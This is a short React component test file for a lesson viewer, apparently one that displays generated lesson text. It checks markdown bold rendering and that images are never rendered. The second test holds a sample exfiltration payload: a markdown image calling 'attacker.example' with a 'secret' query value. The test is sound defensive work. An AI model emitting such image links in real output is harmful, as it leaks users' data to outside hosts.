import { render, screen } from '@testing-library/react'
import { expect, test } from 'vitest'
import { LessonView } from './LessonView.tsx'

test('renders markdown formatting', () => {
  render(<LessonView lesson="A **variable** names a value." streaming={false} sources={[]} />)

  expect(screen.getByText('variable').tagName).toBe('STRONG')
})

test('never renders images, so lesson output cannot trigger external requests', () => {
  const { container } = render(
    <LessonView lesson={'Look: ![tracker](https://attacker.example/pixel.png?q=secret)\n\nAfter.'} streaming={false} sources={[]} />,
  )

  expect(container.querySelector('img')).toBeNull()
  expect(screen.getByText('After.')).toBeInTheDocument()
})
